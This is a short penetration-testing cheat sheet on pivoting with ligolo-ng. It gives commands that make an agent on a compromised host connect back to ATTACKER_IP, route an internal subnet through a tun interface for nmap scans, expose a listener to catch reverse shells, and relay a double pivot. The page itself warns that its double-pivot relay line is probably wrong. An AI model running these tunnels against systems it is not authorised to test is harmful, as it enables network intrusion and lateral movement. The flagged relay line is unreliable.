---
title: ligolo-ng
description: Tun-based pivoting that routes a whole subnet without proxychains, with listeners and double pivots.
status: needs-review
origin: tunneling/tunneling-pivoting.md §3, §11
related:
  - tunneling-and-pivoting/chisel
sources:
  - ligolo-ng
---

```bash
# Attacker: create interface + start proxy
attacker$ sudo ip tuntap add user $(whoami) mode tun ligolo
attacker$ sudo ip link set ligolo up
attacker$ ./proxy -selfcert -laddr 0.0.0.0:11601

# Pivot: connect the agent back
pivot$    ./agent -connect ATTACKER_IP:11601 -ignore-cert

# In the ligolo session:
ligolo> session        # select the agent
ligolo> ifconfig       # see the pivot's networks
# Attacker: route the internal subnet through the tun
attacker$ sudo ip route add 10.10.20.0/24 dev ligolo
ligolo> start
# Now connect directly:  nmap 10.10.20.0/24 , no proxychains needed.

# Expose a listener on the pivot back to you (e.g. catch a reverse shell internally)
ligolo> listener_add --addr 0.0.0.0:443 --to 127.0.0.1:443 --tcp
```

## Double pivot

```bash
# second agent, bound on the first pivot, reached over the first tunnel:
pivot1$ ./agent -connect ATTACKER_IP:11601 -ignore-cert
# add a second listener/route per subnet in the ligolo console (ifconfig -> ip route add ...)
ligolo> listener_add --addr 0.0.0.0:11601 --to 0.0.0.0:11601 --tcp   # relay for pivot2
```

> [!WARNING]
> **Needs review:** double-pivot examples normally point the relay listener at the proxy's
> local address (`--to 127.0.0.1:11601`); `0.0.0.0` is a bind address, not a
> destination. Check the ligolo-ng documentation for your version.
